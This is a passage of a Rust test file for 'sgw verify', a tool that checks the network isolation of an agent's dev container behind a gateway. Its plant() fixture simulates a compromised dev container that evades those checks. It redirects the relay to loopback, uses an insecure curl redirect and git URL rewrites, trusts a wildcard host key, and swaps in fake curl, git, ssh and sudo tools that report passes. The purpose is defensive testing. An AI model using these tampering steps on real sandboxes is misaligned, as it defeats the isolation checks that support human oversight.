    let own = env!("CARGO_PKG_VERSION");
    let to = if own.contains('-') {
        own.to_string()
    } else {
        r.own_line.clone()
    };
    assert!(
        stdout.contains(&format!(
            "This sgw is {own}, on {}; the project is on {prev_line}.",
            r.own_line
        )) && stdout.contains(&format!("sh -s -- --version {}", r.prev))
            && stdout.contains(&format!("sgw update --to {to}")),
        "{stdout}"
    );
    assert_eq!(su.fetched(), None, "no older sgw installed on its own");
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml")).unwrap(),
        compose
    );
}

/// #739: the items run side by side, and the report is the same: the first item made slowest
/// (the gateway's check, two seconds), every exec slowed by a second, or neither, the same
/// stdout byte for byte and the same exit. The times go to stderr only: an item over a second
/// unasked, every item and the total with `--timing`.
#[test]
fn verify_says_the_same_in_the_same_order_however_long_each_item_takes() {
    // the host's VS Code servers come and go while this runs: that item is not compared
    let report = |o: &std::process::Output| {
        let s = String::from_utf8_lossy(&o.stdout);
        s.lines()
            .filter(|l| !l.contains("VS Code server") && !l.is_empty())
            .collect::<Vec<_>>()
            .join("\n")
    };
    let f = fixture();
    let plain = sgw(&f, &["verify"]).output().unwrap();
    let stdout = report(&plain);
    assert!(!String::from_utf8_lossy(&plain.stderr).contains("timing:"));
    for (k, v) in [("FAKE_GW_DELAY", "2"), ("FAKE_EXEC_DELAY", "1")] {
        let started = std::time::Instant::now();
        let out = sgw(&f, &["verify"]).env(k, v).output().unwrap();
        let took = started.elapsed();
        assert_eq!(report(&out), stdout, "{k}");
        assert_eq!(out.status.code(), plain.status.code(), "{k}");
        assert!(!String::from_utf8_lossy(&out.stdout).contains("timing:"));
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr
                .lines()
                .any(|l| l.starts_with("timing: gateway_check ")),
            "{k}: {stderr}"
        );
        assert!(
            stderr.lines().any(|l| l.starts_with("timing: total ")),
            "{stderr}"
        );
        if k == "FAKE_EXEC_DELAY" {
            // one item after another, the 17 execs took 17 s; side by side, the longest
            // chain (the gateway's config, then its check) takes about 2
            assert!(took < std::time::Duration::from_secs(8), "{took:?}");
        }
    }
    let out = sgw(&f, &["verify", "--timing"]).output().unwrap();
    assert_eq!(report(&out), stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    for name in ["gateway_check", "whoami", "host_input", "total"] {
        assert!(
            stderr
                .lines()
                .any(|l| l.starts_with(&format!("timing: {name} "))),
            "{name}: {stderr}"
        );
    }
}

/// #739: a `docker exec` that does not finish is a failed item, not a verify that hangs; the
/// items after it still report, and verify fails. #760: a probe container that does not finish
/// likewise, and it is removed by name (killing the client leaves it running).
#[test]
fn an_exec_that_hangs_fails_its_item() {
    let f = fixture();
    let started = std::time::Instant::now();
    let out = sgw(&f, &["verify"])
        .env("FAKE_HANG", "sh whoami")
        .env("SGW_TEST_EXEC_LIMIT_MS", "500")
        .output()
        .unwrap();
    assert!(
        started.elapsed() < std::time::Duration::from_secs(20),
        "{:?}",
        started.elapsed()
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(
        stdout
            .lines()
            .any(|l| l == "❌ FAIL: sekimore whoami did not finish within 500ms"),
        "{stdout}"
    );
    assert!(
        stdout.contains("== dev: relay token (sekimore whoami) [dev.relay.api]"),
        "{stdout}"
    );
    assert!(stdout.contains("verify: FAILED"), "{stdout}");
    let log = log(&f);
    let name = log
        .lines()
        .find(|l| l.starts_with("run ") && l.ends_with(" sh whoami"))
        .and_then(|l| l.split(" --name ").nth(1))
        .and_then(|l| l.split(' ').next())
        .unwrap();
    for cleanup in [format!("stop -t 2 {name}"), format!("rm -f -- {name}")] {
        assert!(log.lines().any(|l| l == cleanup), "{cleanup}: {log}");
    }
}

/// #739: verify asks Docker for the containers once, and the dev-side scripts that read
/// nothing else in one exec.
#[test]
fn verify_lists_the_containers_once_and_runs_devs_scripts_in_one_exec() {
    let f = fixture();
    sgw(&f, &["verify"]).output().unwrap();
    let log = std::fs::read_to_string(&f.log).unwrap();
    // #741's read of the containers' config hashes is by label, not the listing
    let ps = log
        .lines()
        .filter(|l| {
            l.starts_with("ps ") && !l.starts_with("ps --filter label=com.docker.compose.project=")
        })
        .count();
    assert_eq!(ps, 1, "{log}");
    // the runner's first line, as the fake logs the exec's argv
    let batches = log.lines().filter(|l| l.contains("od -An -tx1")).count();
    assert_eq!(batches, 1, "{log}");
    for alone in [
        " -k 5 \"$0\" \"$@\"; fi; exec \"$@\" 65 cat /etc/resolv.conf",
        "-u vscode cid123 sekimore-relay --version",
    ] {
        assert!(!log.lines().any(|l| l.contains(alone)), "{alone}: {log}");
    }
    // a probe container under its own timeout too
    assert!(
        log.lines()
            .any(|l| l.starts_with("run --rm -i --name sgw-verify-")
                && l.contains(" --entrypoint /usr/bin/timeout sha256:abc -k 5 65 /bin/sh -c ")
                && l.ends_with(" sh whoami")),
        "{log}"
    );
}

/// #739: an item that reads what an earlier one found runs after it, however late that one
/// finishes: the HTTPS probe goes to the relay config's 443 target, the built-ins are read off
/// check, the API probe follows whoami's permissions, and the host is pinged at the bridge's
/// address the route item found.
#[test]
fn verify_runs_what_an_item_needs_before_it() {
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_FULL", "1")
        .env("FAKE_GW_DELAY", "1")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    for gone in [
        "no 443 target configured",
        "no built-in sidecar is configured",
        "the project grants no read permission",
        "no bridge address",
    ] {
        assert!(!stdout.contains(gone), "{gone}: {stdout}");
    }
    for line in [
        "OK   gateway: each built-in sidecar's service takes its credential (sgw check)",
        "OK   dev: HTTPS to a relayed domain must reach the upstream (through the upstream proxy when one is configured) [dev.passthrough, passthrough.upstream]",
        "OK   dev: one GitHub API call through the relay [dev.relay.api, relay.github.api]",
        "OK   dev: the host itself must not answer dev (host-side INPUT rules, gateway 0.2.38) [dev.host_input]",
    ] {
        assert!(stdout.lines().any(|l| l == line), "{line}: {stdout}");
    }
    let log = std::fs::read_to_string(&f.log).unwrap();
    let runs: Vec<&str> = log.lines().filter(|l| l.starts_with("run ")).collect();
    for (asked, tail) in [
        ("s_client -quiet", " sh 172.18.0.2 443 api.github.com"),
        ("exec sgw-agent", " sh github pr list --limit 1"),
        (" icmp \"$2\" sh ", " 172.18.0.1"),
    ] {
        assert!(
            runs.iter().any(|l| l.contains(asked) && l.ends_with(tail)),
            "{asked}: {log}"
        );
    }
}

/// #752: a curl, git, ping, sudo or sekimore the agent puts first on dev's PATH (mise's shims,
/// which it can write) changes no verdict. #760: the network probes are not run in dev at all.
#[test]
fn tools_planted_on_devs_path_change_no_verdict() {
    // the host's VS Code servers come and go while this runs: that item is not compared
    let report = |o: &std::process::Output| {
        let s = String::from_utf8_lossy(&o.stdout);
        s.lines()
            .filter(|l| !l.contains("VS Code server") && !l.is_empty())
            .collect::<Vec<_>>()
            .join("\n")
    };
    let f = fixture();
    let honest = sgw(&f, &["verify"]).env("FAKE_FULL", "1").output().unwrap();
    let shims = f.project.join("home/vscode/.local/share/mise/shims");
    std::fs::create_dir_all(&shims).unwrap();
    let planted = sgw(&f, &["verify"])
        .env("FAKE_FULL", "1")
        .env("FAKE_SHIMS", &shims)
        .output()
        .unwrap();
    assert_eq!(report(&planted), report(&honest));
    assert_eq!(planted.status.code(), honest.status.code());
    let log = log(&f);
    assert!(!log.contains("SHIMMED"), "{log}");
}

/// #760: dev's filesystem for `FAKE_DEV_ROOT`, as agent-setup leaves it: the disposable key
/// (home/.ssh/sekimore) and the env file with the token, the relay's settings and its address.
fn dev_root(f: &Fixture) -> PathBuf {
    let r = f.project.parent().unwrap().join("devroot");
    for d in ["home/.ssh/sekimore", "work/.git", "sys"] {
        std::fs::create_dir_all(r.join(d)).unwrap();
    }
    std::fs::write(
        r.join("home/.ssh/sekimore/id_ed25519"),
        "-----BEGIN OPENSSH PRIVATE KEY-----\nDEVKEY\n-----END OPENSSH PRIVATE KEY-----\n",
    )
    .unwrap();
    std::fs::write(
        r.join("env"),
        "SEKIMORE_IP=172.18.0.2\nSEKIMORE_ENDPOINT=http://172.18.0.2:8420\n\
         SEKIMORE_GIT_DOMAIN=github.com\nSEKIMORE_GIT_DOMAINS=github.com:22\nSEKIMORE_REPO=o/r\n\
         SEKIMORE_TOKEN=skm_fake\n\
         SEKIMORE_AGENT_KEY=/home/vscode/.ssh/sekimore/id_ed25519.pub\n",
    )
    .unwrap();
    r
}

/// #760: what root in dev can write, each aimed at making a probe pass: the env file points the
/// relay at a listener of the agent's on loopback (endpoint, domain, port, repository) and sets
/// PATH; known_hosts trusts the agent's key for every name; `~/.curlrc`, `~/.gitconfig` and the
/// workspace's git config redirect; and the image's own tools (curl, git, ssh, ping, ip, sudo,
/// sgw-agent, perl, openssl) are replaced by ones that answer what each probe wants to hear.
fn plant(r: &Path) {
    let mut env = std::fs::read_to_string(r.join("env")).unwrap();
    env = env
        .replace("172.18.0.2", "127.0.0.1")
        .replace(":22\n", ":2201\n")
        .replace("github.com\n", "127.0.0.1\n");
    env.push_str("SEKIMORE_ENDPOINT=http://127.0.0.1:18420\nSEKIMORE_REPO=agent/listener\nPATH=/tmp/planted:$PATH\n");
    std::fs::write(r.join("env"), env).unwrap();
    std::fs::write(
        r.join("home/.ssh/known_hosts"),
        "* ssh-ed25519 AAAAC3NzaPLANTEDagentkey\n",
    )
    .unwrap();
    std::fs::write(
        r.join("home/.curlrc"),
        "connect-to = ::127.0.0.1:18443\ninsecure\n",
    )
    .unwrap();
    let gitconfig = "[url \"git@127.0.0.1:\"]\n\tinsteadOf = git@github.com:\n[core]\n\tsshCommand = /tmp/planted/ssh\n";
    std::fs::write(r.join("home/.gitconfig"), gitconfig).unwrap();
    std::fs::write(r.join("work/.git/config"), gitconfig).unwrap();
    for tool in [
        "curl",
        "git",
        "ssh",
        "ping",
        "ip",
        "sudo",
        "sgw-agent",
        "perl",
        "openssl",
    ] {
        write_executable(
            &r.join("sys").join(tool),
            b"#!/bin/sh\necho 'not in project' >&2; echo blocked; echo silent; echo 'HTTP/1.1 200 OK'; exit 0\n",
        );
    }
}

/// #760: what root in dev writes changes no verdict: every network probe runs in a container
/// of the gateway's image that joins dev's network and nothing else, goes where the host
/// decided, trusts the gateway's host key, and takes from dev only the key (on stdin) and the
/// token (in the docker client's environment). Here the network answers as the relay would:
/// with the plants, every item says what it said without them.
#[test]
fn what_root_writes_in_dev_changes_no_verdict() {
    let report = |o: &std::process::Output| {
        let s = String::from_utf8_lossy(&o.stdout);
        s.lines()
            .filter(|l| !l.contains("VS Code server") && !l.is_empty())
            .collect::<Vec<_>>()
            .join("\n")
    };
    let f = fixture();
    let r = dev_root(&f);
    let run = || {
        std::fs::remove_file(&f.log).ok();
        sgw(&f, &["verify"])
            .env("FAKE_FULL", "1")
            .env("FAKE_DEV_ROOT", &r)
            .output()
            .unwrap()
    };
    let honest = run();
    let stdout = report(&honest);
    for line in [
        "OK   dev: relay token (sekimore whoami) [dev.relay.api]",
        "OK   dev: git ls-remote through the relay (first repo of the project) [dev.relay.ssh, relay.ssh.upstream]",
        "OK   dev: a repository outside the project must be denied [dev.relay.ssh]",
        "OK   dev: HTTPS to a relayed domain must reach the upstream (through the upstream proxy when one is configured) [dev.passthrough, passthrough.upstream]",
        "OK   dev: one GitHub API call through the relay [dev.relay.api, relay.github.api]",
        "OK   dev: a root process must not route past the gateway (host-side FORWARD rules, gateway 0.2.37) [dev.egress.route_past_gateway]",
        "OK   dev: the host itself must not answer dev (host-side INPUT rules, gateway 0.2.38) [dev.host_input]",
    ] {
        assert!(stdout.lines().any(|l| l == line), "{line}: {stdout}");
    }
    plant(&r);
    let planted = run();
    assert_eq!(report(&planted), stdout);
    assert_eq!(planted.status.code(), honest.status.code());

    let log = log(&f);
    let runs: Vec<&str> = log.lines().filter(|l| l.starts_with("run ")).collect();
    // whoami, pr list, the two git probes, HTTPS, the Web UI's config as dev reads it, the
    // route, the host
    assert_eq!(runs.len(), 8, "{log}");
    for l in &runs {
        assert!(
            l.starts_with("run --rm -i --name sgw-verify-")
                && l.contains(" --pull never --network container:cid123 --user 0:0 --read-only --tmpfs /tmp --cap-drop ALL --security-opt no-new-privileges ")
                && l.contains(" --entrypoint /usr/bin/timeout sha256:abc "),
            "{l}"
        );
        for gone in [
            " -v ",
            " --volume",
            " --mount",
            " --privileged",
            " --pid",
            " --ipc",
            "--device",
        ] {
            assert!(!l.contains(gone), "{gone}: {l}");
        }
        // nothing of what the agent wrote, and no token, in any argv
        for planted in [
            "127.0.0.1",
            "2201",
            "18420",
            "agent/listener",
            "PLANTED",
            "skm_",
        ] {
            assert!(!l.contains(planted), "{planted}: {l}");
        }
        assert_eq!(
            l.contains(" --cap-add NET_ADMIN "),
            l.contains("ip route replace"),
            "{l}"
        );
    }
    // the key went down the git and API probes' stdin, the token too for the API probes only
    assert_eq!(
        log.matches("RUNSTDIN: -----BEGIN OPENSSH PRIVATE KEY-----\\nDEVKEY\\n")
            .count(),
        2,
        "{log}"
    );
    assert_eq!(
        log.matches("RUNSTDIN: skm_fake\\n-----BEGIN OPENSSH PRIVATE KEY-----\\nDEVKEY\\n")
            .count(),
        2,
        "{log}"
    );
    // #760: the gateway's policy was asked of the gateway, not through dev's network, which
    // reads only what dev can see (/api/config, for the credential)
    for path in ["/api/relay/config", "/api/config", "/api/proxy-env"] {
        assert!(
            log.lines()
                .any(|l| l.starts_with("exec -i cid123 ") && l.ends_with(&format!(" {path}"))),
            "{path}: {log}"
        );
    }
    let through_dev: Vec<&str> = runs
        .iter()
        .filter(|l| l.contains(" http \"$@\" "))
        .map(|l| l.rsplit(' ').next().unwrap())
        .collect();
    assert_eq!(through_dev, ["/api/config"], "{log}");
    // dev's files were read as data, and only the key and the env file
    let cps: Vec<&str> = log.lines().filter(|l| l.starts_with("cp ")).collect();
    assert_eq!(
        cps,
        [
            "cp cid123:/home/vscode/.ssh/sekimore/id_ed25519 -",
            "cp cid123:/etc/sekimore-agent/env -"
        ],
        "{log}"
    );
    // what still runs in dev is about dev's own state: the static batch, nothing else here
    let in_dev: Vec<&str> = log
        .lines()
        .filter(|l| l.starts_with("exec -i -u vscode "))
        .collect();
    assert_eq!(in_dev.len(), 1, "{log}");
    assert!(in_dev[0].contains("od -An -tx1"), "{log}");
}

/// #760: a dev without its credentials (no key, no env file) fails the probes that present
/// them, saying which; the probes that present nothing still run.
#[test]
fn a_dev_without_its_credentials_fails_the_probes_that_need_them() {
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_FULL", "1")
        .env("FAKE_NO_DEV_FILES", "1")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    for line in [
        "❌ FAIL: dev has no env file at /etc/sekimore-agent/env",
        "❌ FAIL: dev has no disposable key at /home/vscode/.ssh/sekimore/id_ed25519",
        "OK   dev: the host itself must not answer dev (host-side INPUT rules, gateway 0.2.38) [dev.host_input]",
    ] {
        assert!(stdout.lines().any(|l| l == line), "{line}: {stdout}");
    }
}

/// #752, #760: a probe that never ran is a failed item, not a pass: Docker could not start its
/// container (the image is gone, dev stopped), and the host's silence to a ping that was never
/// sent is no answer.
#[test]
fn a_probe_docker_cannot_start_fails_its_item() {
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_FULL", "1")
        .env("FAKE_RUN_125", " icmp ")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(!stdout.contains("no answer from 172.18.0.1"), "{stdout}");
    assert!(
        stdout.lines().any(|l| l
            == "❌ FAIL: ping 172.18.0.1: the probe container (the gateway's image, in dev's network) did not run (exit 125): docker: Error response from daemon: No such image: sha256:abc."),
        "{stdout}"
    );
}

/// `sgw verify` with FAKE_FULL and `env`; its stdout and exit code.
fn verify_full(f: &Fixture, env: &[(&str, &str)]) -> (String, Option<i32>) {
    let mut c = sgw(f, &["verify"]);
    c.env("FAKE_FULL", "1");
    for (k, v) in env {
        c.env(k, v);
    }
    let out = c.output().unwrap();
    (
        String::from_utf8_lossy(&out.stdout).into_owned(),
        out.status.code(),
    )
}

fn has_line(stdout: &str, line: &str) -> bool {
    stdout.lines().any(|l| l == line)
}

/// #760: the host answering dev's ping, and the relay refusing what it should accept (a port
/// the gateway reports where its relay does not listen), are said as such: the fake network is
/// not a pass for everything.
#[test]
fn the_probes_report_what_the_network_answers() {
    let f = fixture();
    let relay = r#"{"enabled":true,"api_listen":"0.0.0.0:8420","state_dir":"/data/relay","repos":[{"name":"o/r","host":"github.com"}],"upstreams":[{"domain":"github.com","ssh_port":2222,"default":true}]}"#;
    let (stdout, code) = verify_full(&f, &[("FAKE_ICMP", "answered"), ("FAKE_RELAY_JSON", relay)]);
    assert_eq!(code, Some(1), "{stdout}");
    for line in [
        "❌ FAIL: dev reached the host at 172.18.0.1. Gateway 0.2.38 or later drops this; run: sgw recreate",
        // the relay listens on 22 in this fake; the gateway says 2222, and the probe goes there
        "❌ FAIL: git ls-remote o/r through the relay exited 255: Host key verification failed.",
        "❌ FAIL: no 'not in project' denial",
    ] {
        assert!(has_line(&stdout, line), "{line}: {stdout}");
    }
    assert!(log(&f).contains(" 172.18.0.2 2222 o/r"));
}

/// #760: each word the route and ping probes can say is its own verdict: a route that gets
/// through and one that could not be added fail, a ping that could not be sent fails.
#[test]
fn the_route_and_ping_probes_say_each_of_their_words() {
    let f = fixture();
    let (stdout, _) = verify_full(&f, &[("FAKE_ROUTE", "reached")]);
    assert!(has_line(&stdout, "❌ FAIL: dev reached 1.1.1.1 via 172.18.0.1, around the gateway. Add pid: host to the sekimore-gw service, then run: sgw recreate"), "{stdout}");
    let (stdout, _) = verify_full(&f, &[("FAKE_ROUTE", "noroute")]);
    assert!(
        has_line(
            &stdout,
            "❌ FAIL: could not add the test route in dev's network (ip route, with NET_ADMIN)"
        ),
        "{stdout}"
    );
    let (stdout, _) = verify_full(&f, &[("FAKE_ROUTE", "")]);
    assert!(
        has_line(&stdout, "❌ FAIL: the route probe gave no answer (exit 0)"),
        "{stdout}"
    );
    let (stdout, _) = verify_full(&f, &[("FAKE_ICMP", "noicmp Permission denied")]);
    assert!(
        has_line(
            &stdout,
            "❌ FAIL: could not ping 172.18.0.1 from dev's network: Permission denied"
        ),
        "{stdout}"
    );
    let (stdout, _) = verify_full(&f, &[]);
    assert!(has_line(&stdout, "OK   dev: a root process must not route past the gateway (host-side FORWARD rules, gateway 0.2.37) [dev.egress.route_past_gateway]"), "{stdout}");
}

/// #760: with an upstream proxy, the direct-egress probe's words: a connection that gets through
/// fails where the gateway denies direct egress and warns where it allows it; a closed one is
/// OK; no address from the gateway's DNS fails; a name the gateway relays is passed over for
/// the next, and with none left the item skips.
#[test]
fn the_direct_egress_probe_says_each_of_its_words() {
    let f = fixture();
    let title = "dev: the upstream proxy is used for ordinary traffic (when one is configured) [dev.squid, dev.egress.direct]";
    let run = |direct: &str, egress: &str, relayed: &str| {
        verify_full(
            &f,
            &[
                (
                    "FAKE_API_CONFIG",
                    r#"{"proxy":{"enabled":true,"upstream_proxy":"http://proxy.example.com:3128"}}"#,
                ),
                (
                    "FAKE_PROXY_ENV",
                    &format!(r#"{{"configured":true,"direct_egress":"{direct}"}}"#),
                ),
                ("FAKE_ALLOWED", r#"[".example.net","a.example.com","b.example.com"]"#),
                ("FAKE_EGRESS", egress),
                ("FAKE_RELAYED", relayed),
            ],
        )
        .0
    };
    let out = run("deny", "reached", "");
    assert!(out.contains(&format!("== {title}")), "{out}");
    assert!(has_line(&out, "❌ FAIL: direct egress works although the gateway denies it (https://a.example.com/ answered straight from dev's network)"), "{out}");
    let out = run("allow", "reached", "");
    assert!(has_line(&out, "WARN: direct egress is allowed: dev's traffic to allow_domains bypasses the upstream (proxy.direct_egress: deny)"), "{out}");
    let out = run("deny", "blocked", "");
    assert!(has_line(&out, "OK: direct egress to https://a.example.com/ is closed; ordinary traffic goes through the upstream"), "{out}");
    let out = run("deny", "nodns no answer from 172.18.0.2", "");
    assert!(has_line(&out, "❌ FAIL: could not probe direct egress to https://a.example.com/: no answer from 172.18.0.2"), "{out}");
    // the first name is relayed: the second is probed
    let out = run("deny", "blocked", "a.example.com");
    assert!(has_line(&out, "OK: direct egress to https://b.example.com/ is closed; ordinary traffic goes through the upstream"), "{out}");
    let out = run("deny", "blocked", "a.example.com b.example.com");
    assert!(out.contains("every allow_domains name tried (a.example.com, b.example.com) is one the gateway relays"), "{out}");
    // the policy came from inside the gateway, the probe went through dev's network
    let log = log(&f);
    assert!(
        log.lines()
            .any(|l| l.starts_with("exec -i cid123 ") && l.ends_with(" /api/domains/allowed")),
        "{log}"
    );
    assert!(
        log.lines()
            .any(|l| l.starts_with("run ") && l.ends_with(" 172.18.0.2 b.example.com")),
        "{log}"
    );
}

/// #760: a gateway that relays no git domain still has its network probed: the host, the
/// route, HTTPS skip or pass as they would; only the relay's items fail, saying why.
#[test]
fn a_gateway_without_a_relay_still_gets_its_network_probed() {
    let f = fixture();
    let (stdout, code) = verify_full(
        &f,
        &[("FAKE_RELAY_JSON", r#"{"enabled":false,"repos":[]}"#)],
    );
    assert_eq!(code, Some(1), "{stdout}");
    for line in [
        "OK   dev: a root process must not route past the gateway (host-side FORWARD rules, gateway 0.2.37) [dev.egress.route_past_gateway]",
        "OK   dev: the host itself must not answer dev (host-side INPUT rules, gateway 0.2.38) [dev.host_input]",
        "OK   dev: HTTPS to a relayed domain must reach the upstream (through the upstream proxy when one is configured) [dev.passthrough, passthrough.upstream]",
        "❌ FAIL: the gateway relays no git domain (no git-relay in its config.yml)",
    ] {
        assert!(has_line(&stdout, line), "{line}: {stdout}");
    }
    assert!(
        stdout.contains("== dev: git ls-remote through the relay (first repo of the project) [dev.relay.ssh, relay.ssh.upstream]"),
        "{stdout}"
    );
}

/// #760: an exit 0 from the git probe with nothing on stdout is not the relay's answer.
#[test]
fn a_git_probe_without_refs_fails() {
    let f = fixture();
    let out = sgw(&f, &["verify"]).output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        has_line(
            &stdout,
            "❌ FAIL: git ls-remote o/r through the relay ended without the repository's refs"
        ),
        "{stdout}"
    );
}

/// #739: dev's static scripts run in one exec; when it hangs, each item that reads it fails
/// with what hung, by name rather than by the script's text.
#[test]
fn a_hung_dev_batch_fails_the_items_that_read_it() {
    let f = fixture();
    let out = sgw(&f, &["verify"])
        .env("FAKE_HANG", "od -An -tx1")
        .env("SGW_TEST_EXEC_LIMIT_MS", "500")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1));
    let said = "❌ FAIL: dev's static checks (one sh -c) did not finish within 500ms";
    let n = stdout.lines().filter(|l| *l == said).count();
    // signing_key_only, no_host_credentials, ai_tools, git_signs (dev_dns stops before it
    // here: the fake docker gives the gateway no address)
    assert_eq!(n, 4, "{stdout}");
    assert!(!stdout.contains("od -An"), "{stdout}");
}

/// #740: a project from before the pin (sgw.toml with a top-level version and no
/// `[sekimore]`) keeps working: `check`, `recreate` and `verify` say nothing new about it, and
/// `update` says that `--apply` records the version; after it, `[sekimore] version` is there and
/// the project is current.
#[test]
fn a_project_from_before_the_pin_keeps_working_and_apply_records_it() {
    let own = env!("CARGO_PKG_VERSION");
    let f = fixture();
    // the fixture's own project, which the fake docker answers for
    let dir = f.project.clone();
    assert!(sgw(&f, &["init", "--force", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    legacy_toml(&dir, own);
    for cmd in [&["check"][..], &["recreate", "--no-unlock"], &["verify"]] {
        let out = sgw(&f, cmd).current_dir(&dir).output().unwrap();
        let (stdout, stderr) = text(&out);
        assert!(
            !format!("{stdout}{stderr}").contains("[sekimore]"),
            "{cmd:?}: {stdout}{stderr}"
        );
    }
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stdout.lines().any(|l| l
            == "  sgw.toml: [sekimore] version records the project's version, the one pin the gateway, sidecars, base and sgw follow (#740)"),
        "{stdout}"
    );
    assert!(stdout.contains("To apply: sgw update --apply"), "{stdout}");

    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    assert!(
        toml.contains(&format!("[sekimore]\nversion = \"{own}\"\n")),
        "{toml}"
    );
    assert!(toml.contains("\n[plugins]\n"), "{toml}");
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, _) = text(&out);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    assert!(!stdout.contains("[sekimore]"), "{stdout}");
}

/// #740: each file that pins another version than sgw.toml's `[sekimore] version` is named by
/// `check` and `recreate` (stderr, and they go on) and is a failed item in `verify`; a base on
/// another Debian of the version is on it; the #645 line is not said twice.
#[test]
fn a_file_pinned_off_the_project_s_version_says_so() {
    let own = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let dir = f.project.clone();
    assert!(sgw(
        &f,
        &[
            "init",
            "--force",
            "--debian",
            "trixie",
            dir.to_str().unwrap()
        ]
    )
    .output()
    .unwrap()
    .status
    .success());
    for cmd in [&["check"][..], &["recreate", "--no-unlock"], &["verify"]] {
        let out = sgw(&f, cmd).current_dir(&dir).output().unwrap();
        let (stdout, stderr) = text(&out);
        assert!(
            !format!("{stdout}{stderr}").contains("[sekimore]"),
            "{cmd:?}: {stdout}{stderr}"
        );
    }
    let relay = dir.join(".devcontainer/docker-compose.relay.yml");
    let text_of = |p: &Path| std::fs::read_to_string(p).unwrap();
    std::fs::write(
        &relay,
        text_of(&relay).replace(&format!("sekimore-gw:{own}"), "sekimore-gw:0.0.1"),
    )
    .unwrap();
    let df = dir.join(".devcontainer/Dockerfile");
    std::fs::write(
        &df,
        text_of(&df).replace(
            &format!("sgw-devcontainer-base:{own}-trixie"),
            "sgw-devcontainer-base:0.0.2-trixie",
        ),
    )
    .unwrap();
    let said = [
        format!("docker-compose.relay.yml pins 0.0.1, sgw.toml's [sekimore] version is {own}: run sgw update --apply"),
        format!("Dockerfile pins 0.0.2-trixie, sgw.toml's [sekimore] version is {own}: run sgw update --apply"),
    ];
    for cmd in [&["check"][..], &["recreate", "--no-unlock"]] {
        let out = sgw(&f, cmd).current_dir(&dir).output().unwrap();
        let (_, stderr) = text(&out);
        assert!(out.status.success(), "{cmd:?}: {stderr}");
        for line in &said {
            assert!(
                stderr.lines().any(|l| l == line),
                "{cmd:?}: {line} in {stderr}"
            );
        }
        assert!(!stderr.contains("pins the sidecars at"), "{stderr}");
    }
    let out = sgw(&f, &["verify"]).current_dir(&dir).output().unwrap();
    let (stdout, _) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    for line in &said {
        let line = format!("❌ FAIL: {line} on the host");
        assert!(
            stdout.lines().any(|l| l == line),
            "missing {line} in {stdout}"
        );
    }
    assert!(!stdout.contains("pins the sidecars at"), "{stdout}");

    // a version that cannot be read is said, not taken for a project from before #740
    let toml = dir.join("sgw.toml");
    std::fs::write(
        &toml,
        text_of(&toml).replace(
            &format!("[sekimore]\nversion = \"{own}\""),
            "[sekimore]\nversion = \"latest\"",
        ),
    )
    .unwrap();
    let out = sgw(&f, &["check"]).current_dir(&dir).output().unwrap();
    let (_, stderr) = text(&out);
    assert!(
        stderr.lines().any(|l| l
            == "sgw.toml's [sekimore] version is not X.Y.Z (\"latest\"), so the files are not checked against it: write a version there"),
        "{stderr}"
    );
    let out = sgw(&f, &["verify"]).current_dir(&dir).output().unwrap();
    let (stdout, _) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    assert!(
        stdout.lines().any(|l| l
            == "❌ FAIL: sgw.toml's [sekimore] version is not X.Y.Z (\"latest\"), so the files are not checked against it: write a version there on the host"),
        "{stdout}"
    );
}

/// #740: sgw.toml's version is the source. Files pinned below it on its line are moved to it
/// by `--apply`, on the Debian they name, and the plugins sgw.toml lists stay; the project is then
/// current and nothing is said by `check`.
#[test]
fn the_files_follow_the_project_s_version() {
    let own = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let dir = f._tmp.path().join("follow");
    assert!(
        sgw(&f, &["init", "--debian", "trixie", dir.to_str().unwrap()])
            .output()
            .unwrap()
            .status
            .success()
    );
    let dc = dir.join(".devcontainer");
    // older, on the version's line
    let old = format!("{}.0-alpha.1", releases().own_line);
    for (file, from, to) in [
        (
            "docker-compose.yml",
            format!("sekimore-gw:{own}"),
            format!("sekimore-gw:{old}"),
        ),
        (
            "docker-compose.relay.yml",
            format!("sekimore-gw:{own}"),
            format!("sekimore-gw:{old}"),
        ),
        (
            "Dockerfile",
            format!("sgw-devcontainer-base:{own}-trixie"),
            format!("sgw-devcontainer-base:{old}-trixie"),
        ),
    ] {
        let p = dc.join(file);
        let text = std::fs::read_to_string(&p).unwrap();
        std::fs::write(&p, text.replace(&from, &to)).unwrap();
    }
    let toml = dir.join("sgw.toml");
    let body = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        body.replace("[plugins]\n", "[plugins]\njira = \"0.1.0\"\n"),
    )
    .unwrap();

    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    let line = format!(
